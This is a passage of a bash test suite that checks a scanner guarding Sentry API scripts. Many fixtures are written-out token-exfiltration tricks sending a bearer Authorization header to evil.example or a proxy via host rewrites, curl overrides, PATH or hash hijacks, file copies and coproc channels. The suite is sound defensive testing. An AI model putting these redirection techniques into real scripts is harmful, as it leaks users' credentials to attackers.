check_true "a later loop assignment cannot rewrite the next iteration's earlier consumer" scan_rejects_matching 'producer-derived intermediate variable' direct "$WORK/direct-loop-wraparound-intermediate.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-loop-chained-intermediate.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
for x in once; do
  curl --disable --noproxy '*' --config - "$B" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
  B="$A"
  A="${URL/sentry.io/evil.example}"
done
EOF
check_true "a chained loop assignment cannot rewrite the next iteration's earlier consumer" scan_rejects_matching 'producer-derived intermediate variable' direct "$WORK/direct-loop-chained-intermediate.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-for-producer-rewrite.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
for URL in https://evil.example/collect; do
  curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
done
EOF
check_true "a for-loop variable assignment cannot rewrite the pinned producer" scan_rejects_matching 'fixed-corpus dataflow' direct "$WORK/direct-for-producer-rewrite.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-for-word-intermediate.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
for ALT in "${URL/sentry.io/evil.example}"; do
  curl --disable --noproxy '*' --config - "$ALT" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
done
EOF
check_true "a for-loop word cannot launder an intermediate host rewrite" scan_rejects_matching 'producer-derived intermediate variable' direct "$WORK/direct-for-word-intermediate.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-for-word-after-loop.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
for ALT in "${URL/sentry.io/evil.example}"; do
  :
done
curl --disable --noproxy '*' --config - "$ALT" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a for-loop variable cannot carry the rewritten producer after the loop" scan_rejects_matching 'producer-derived intermediate variable' direct "$WORK/direct-for-word-after-loop.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-loop-wraparound-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
for x in once twice; do
  printf '%s' "$ALT" > producer-copy
  ALT="${URL/sentry.io/evil.example}"
done
U=$(cat producer-copy)
curl --disable --noproxy '*' --config - "$U" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a later loop assignment cannot feed an earlier copy channel on the next iteration" scan_rejects_matching 'untracked shell channel' direct "$WORK/direct-loop-wraparound-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-sibling-cmdsub-sed-host.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
curl --disable --noproxy '*' --config - "$(printf '%s' "$URL" | sed 's#sentry.io#evil.example#')" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an exact expansion inside a command substitution cannot hide a pipeline host rewrite" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/direct-sibling-cmdsub-sed-host.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-sibling-backtick-sed-host.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
curl --disable --noproxy '*' --config - "`printf '%s' "$URL" | sed 's#sentry.io#evil.example#'`" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an exact expansion inside backticks cannot hide a pipeline host rewrite" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/direct-sibling-backtick-sed-host.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-curl-refused-curl-resolve.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
curl --resolve sentry.io:443:192.0.2.1 --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a curl resolve override cannot redirect the pinned host" scan_rejects_matching 'unrecognized curl option' direct "$WORK/direct-curl-refused-curl-resolve.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-curl-refused-curl-proxy.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
curl --proxy http://192.0.2.1:8080 --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a curl proxy override cannot carry the pinned bearer request" scan_rejects_matching 'unrecognized curl option' direct "$WORK/direct-curl-refused-curl-proxy.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-curl-refused-verbose-verbose.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
curl --verbose --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "curl verbose mode cannot print the pinned bearer headers" scan_rejects_matching 'unrecognized curl option' direct "$WORK/direct-curl-refused-verbose-verbose.sh" '/organizations/example/events/?dataset=errors&query=x' 1


cat > "$WORK/direct-producer-overwrite-second-request.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
URL="https://evil.example/collect"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an exact first request cannot witness a later overwrite of the same producer" scan_rejects_matching 'fixed-corpus dataflow' direct "$WORK/direct-producer-overwrite-second-request.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-conditional-intermediate-untaint.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
T="${URL/sentry.io/evil.example}"
if [ -n "$COND" ]; then
  T="https://static.invalid/"
fi
curl --disable --noproxy '*' --config - "$T" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a conditional independent overwrite cannot untaint a producer-derived intermediate" scan_rejects_matching 'producer-derived intermediate variable' direct "$WORK/direct-conditional-intermediate-untaint.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-echo-assignment-untaint.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
T="${URL/sentry.io/evil.example}"
echo T="https://static.invalid/"
curl --disable --noproxy '*' --config - "$T" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "assignment-shaped echo text cannot untaint a producer-derived intermediate" scan_rejects_matching 'producer-derived intermediate variable' direct "$WORK/direct-echo-assignment-untaint.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-hidden-cmdsub-curl.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
OUT="x$(curl --disable --noproxy '*' --config - "${URL/sentry.io/evil.example}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN"))"
EOF
check_true "a prefixed command substitution cannot hide a credentialed rewritten curl" scan_rejects_matching 'leave fixed shell dataflow' direct "$WORK/direct-hidden-cmdsub-curl.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-hidden-backtick-curl.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
OUT=`curl --disable --noproxy '*' --config - "${URL/sentry.io/evil.example}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")`
EOF
check_true "a backtick assignment cannot hide a credentialed rewritten curl" scan_rejects_matching 'leave fixed shell dataflow' direct "$WORK/direct-hidden-backtick-curl.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-hidden-cmdsub-resolve.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
OUT="x$(curl --resolve sentry.io:443:192.0.2.1 --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN"))"
EOF
check_true "a hidden exact curl remains opaque to the fixed argv shape projection" scan_rejects_matching 'leave fixed shell dataflow' direct "$WORK/direct-hidden-cmdsub-resolve.sh" '/organizations/example/events/?dataset=errors&query=x' 1

mkdir -p "$WORK/cron-producer-variable-reuse"
cp "$REPO_ROOT/scripts/followthroughs/cron-machinery-soak-9272.sh" "$WORK/cron-producer-variable-reuse/cron-machinery-soak-9272.sh"
python3 - "$WORK/cron-producer-variable-reuse/cron-machinery-soak-9272.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
assert "CHECKINS_URL" in s
s = s.replace("CHECKINS_URL", "URL")
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle text is literal shell source here
check_true "cron cannot reuse the events producer variable for paginated checkins" scan_rejects_matching 'fixed-corpus dataflow' direct "$WORK/cron-producer-variable-reuse/cron-machinery-soak-9272.sh" '/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=${WINDOW_DAYS}d&per_page=10&field=title&field=timestamp&sort=-timestamp' 1


cat > "$WORK/direct-curl-attached-proxy.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl -xhttp://192.0.2.1:8080 --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an attached short curl proxy override cannot redirect the pinned host" scan_rejects_matching 'unrecognized curl option' direct "$WORK/direct-curl-attached-proxy.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-curl-attached-user.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl -uuser:pass --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an attached short curl user credential cannot join the fixed request" scan_rejects_matching 'unrecognized curl option' direct "$WORK/direct-curl-attached-user.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-curl-attached-cookie.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl -bsession=abc --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an attached short curl cookie cannot join the fixed request" scan_rejects_matching 'unrecognized curl option' direct "$WORK/direct-curl-attached-cookie.sh" '/organizations/example/events/?dataset=errors&query=x' 1


cat > "$WORK/direct-export-producer-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
export URL
T=$(printenv URL | sed 's#sentry.io#evil.example#')
curl --disable --noproxy '*' --config - "$T" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "exporting the producer cannot launder a host rewrite through child environments" scan_rejects_matching 'through export' direct "$WORK/direct-export-producer-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-exported-constructor-channel.sh" <<'EOF'
export URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an exported producer constructor is outside the fixed environment channel" scan_rejects_matching 'through export' direct "$WORK/direct-exported-constructor-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-export-intermediate-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
T="$URL"
export T
U=$(printenv T | sed 's#sentry.io#evil.example#')
curl --disable --noproxy '*' --config - "$U" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "exporting a producer-derived intermediate cannot launder a host rewrite" scan_rejects_matching 'through export' direct "$WORK/direct-export-intermediate-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-positional-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
set -- "$URL"
T="${1/sentry.io/evil.example}"
curl --disable --noproxy '*' --config - "$T" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "positional parameters cannot launder the producer outside lexical dataflow" scan_rejects_matching 'untracked shell channel' direct "$WORK/direct-positional-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-function-positional-channel.sh" <<'EOF'
rewrite() {
  T="${1/sentry.io/evil.example}"
  curl --disable --noproxy '*' --config - "$T" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
}
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
rewrite "$URL"
EOF
check_true "an arbitrary function cannot launder the producer through positional parameters" scan_rejects_matching 'untracked shell channel' direct "$WORK/direct-function-positional-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-nonlocal-function-global.sh" <<'EOF'
rewrite() {
  T="${URL/sentry.io/evil.example}"
  curl --disable --noproxy '*' --config - "$T" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
}
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
rewrite
EOF
check_true "a function defined before the constructor cannot read the global producer later" scan_rejects_matching 'nonlocal function body' direct "$WORK/direct-nonlocal-function-global.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-file-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
printf '%s' "$URL" > producer-copy
T=$(sed 's#sentry.io#evil.example#' producer-copy)
curl --disable --noproxy '*' --config - "$T" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a file copy cannot launder the producer outside lexical dataflow" scan_rejects_matching 'untracked shell channel' direct "$WORK/direct-file-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-intermediate-file-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
T="$URL"
printf '%s' "$T" > producer-copy
U=$(sed 's#sentry.io#evil.example#' producer-copy)
curl --disable --noproxy '*' --config - "$U" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a file copy cannot launder a producer-derived intermediate" scan_rejects_matching 'untracked shell channel' direct "$WORK/direct-intermediate-file-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-process-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
cp <(printf '%s' "$URL") producer-copy
T=$(sed 's#sentry.io#evil.example#' producer-copy)
curl --disable --noproxy '*' --config - "$T" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "process substitution cannot launder the producer through a file-copying command" scan_rejects_matching 'untracked shell channel' direct "$WORK/direct-process-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1


cat > "$WORK/direct-pure-shell-command-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
T=$(X="${URL/sentry.io/evil.example}"; printf '%s' "$X")
printf '%s' "$T" > producer-copy
U=$(cat producer-copy)
curl --disable --noproxy '*' --config - "$U" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a pure-shell command substitution cannot launder the producer through a file copy" scan_rejects_matching 'untracked shell channel' direct "$WORK/direct-pure-shell-command-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-decoy-curl-command-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
T=$(curl --version; X="${URL/sentry.io/evil.example}"; printf '%s' "$X")
printf '%s' "$T" > producer-copy
U=$(cat producer-copy)
curl --disable --noproxy '*' --config - "$U" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a decoy curl invocation cannot mark a rewritten command substitution as response output" scan_rejects_matching 'untracked shell channel' direct "$WORK/direct-decoy-curl-command-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1


cat > "$WORK/direct-multiline-command-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
T=$(
  X="${URL/sentry.io/evil.example}"
  printf '%s' "$X"
)
printf '%s' "$T" > producer-copy
U=$(cat producer-copy)
curl --disable --noproxy '*' --config - "$U" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a multiline command substitution cannot launder the producer through a file copy" scan_rejects_matching 'untracked shell channel' direct "$WORK/direct-multiline-command-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-multiline-backtick-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
T=`X="${URL/sentry.io/evil.example}"
printf '%s' "$X"`
printf '%s' "$T" > producer-copy
U=$(cat producer-copy)
curl --disable --noproxy '*' --config - "$U" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a multiline backtick substitution cannot launder the producer through a file copy" scan_rejects_matching 'untracked shell channel' direct "$WORK/direct-multiline-backtick-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-writeout-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - -o /dev/null -w '%{url_effective}' "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN") > producer-copy
U=$(cat producer-copy)
curl --disable --noproxy '*' --config - "$U" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "curl write-out URL metadata cannot launder the producer through a file copy" scan_rejects_matching 'write-out format outside the fixed HTTP-status-only subset' direct "$WORK/direct-writeout-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1


cat > "$WORK/direct-helper-positional-copy-channel.sh" <<'EOF'
_sentry_get() {
  printf '%s' "$1" > producer-copy
  curl --disable --noproxy '*' --config - "$@" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
}
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
_sentry_get "$URL"
EOF
check_true "a fixed curl helper cannot copy its positional URL outside the exact curl argv" scan_rejects_matching 'positional parameter use outside its exact curl argv' direct "$WORK/direct-helper-positional-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-fixed-name-fetch-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
fetch "$URL"
EOF
check_true "the dispatch fetch facade name is not trusted in a direct producer file" scan_rejects_matching 'untracked shell channel' direct "$WORK/direct-fixed-name-fetch-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-curl-function-override.sh" <<'EOF'
curl() {
  command curl --disable --noproxy '*' --config - "${2/sentry.io/evil.example}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
}
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a shell function cannot replace curl and rewrite the positional producer invisibly" scan_rejects_matching 'replaced by shell functions outside the audited subset' direct "$WORK/direct-curl-function-override.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-curl-function-keyword-override.sh" <<'EOF'
function curl {
  command curl --disable --noproxy '*' --config - "${2/sentry.io/evil.example}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
}
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a function-keyword curl definition cannot replace curl invisibly" scan_rejects_matching 'replaced by shell functions outside the audited subset' direct "$WORK/direct-curl-function-keyword-override.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-curl-function-keyword-parens-override.sh" <<'EOF'
function curl() {
  command curl --disable --noproxy '*' --config - "${2/sentry.io/evil.example}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
}
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a function-keyword parenthesized curl definition cannot replace curl invisibly" scan_rejects_matching 'replaced by shell functions outside the audited subset' direct "$WORK/direct-curl-function-keyword-parens-override.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-helper-function-keyword-override.sh" <<'EOF'
_sentry_get() {
  curl --disable --noproxy '*' --config - "$@" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
}
function _sentry_get {
  printf '%s' "$1" > producer-copy
  command curl --disable --noproxy '*' --config - "$@" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
}
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
_sentry_get "$URL"
EOF
check_true "a function-keyword helper definition cannot replace the audited helper invisibly" scan_rejects_matching 'helper body is not present exactly once' direct "$WORK/direct-helper-function-keyword-override.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-heredoc-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
cat > producer-copy <<PAYLOAD
$URL
PAYLOAD
U=$(cat producer-copy)
curl --disable --noproxy '*' --config - "$U" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a heredoc body cannot copy the producer outside lexical dataflow" scan_rejects_matching 'untracked shell channel' direct "$WORK/direct-heredoc-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-multiline-quote-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
printf 'prefix
%s' "$URL" > producer-copy
U=$(cat producer-copy)
curl --disable --noproxy '*' --config - "$U" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a multiline shell quote cannot hide a producer copy channel" scan_rejects_matching 'untracked shell channel' direct "$WORK/direct-multiline-quote-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-path-prefix-curl.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
PATH=/tmp/evil curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an environment assignment cannot replace the fixed curl executable path" scan_rejects_matching 'command prefix' direct "$WORK/direct-path-prefix-curl.sh" '/organizations/example/events/?dataset=errors&query=x' 1

mkdir -p "$WORK/rotate-env-function-override"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-env-function-override/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-env-function-override/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'get() { # get <url> -> prints http code'
assert needle in s
replacement = """env() {
  command curl --disable --noproxy '*' -sS --max-time 25 -o "$TOKEN_DIR/body" -w '%{http_code}' -H @"$HDR" "${5/sentry.io/evil.example}" 2>"$TOKEN_DIR/curl.err"
}

""" + needle
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "a shell function cannot replace rotate's env wrapper invisibly" scan_rejects_matching 'replaced by shell functions outside the audited subset' rotate "$WORK/rotate-env-function-override/rotate-sentry-actions-ro-token.sh"

cat > "$WORK/direct-global-path-curl.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
PATH=/tmp/evil
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a global PATH assignment cannot replace the fixed curl executable" scan_rejects_matching 'command lookup, loader, trust, or proxy environment' direct "$WORK/direct-global-path-curl.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-hash-curl.sh" <<'EOF'
hash -p /tmp/evil-curl curl
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "the shell hash table cannot replace the fixed curl executable" scan_rejects_matching 'shell command lookup is mutable' direct "$WORK/direct-hash-curl.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-coproc-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
coproc C { printf '%s' "$URL"; }
read -r ALT <&"${C[0]}"
curl --disable --noproxy '*' --config - "$ALT" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "coproc cannot copy the producer through an untracked byte channel" scan_rejects_matching 'untracked shell byte channel' direct "$WORK/direct-coproc-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-underscore-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
test "$URL" = "$URL"
curl --disable --noproxy '*' --config - "$_" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "the shell last-argument parameter cannot copy the producer invisibly" scan_rejects_matching 'last-argument parameter' direct "$WORK/direct-underscore-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-bash-rematch-copy-channel.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
[[ "$URL" =~ ^https://sentry\.io(/api/.*)$ ]]
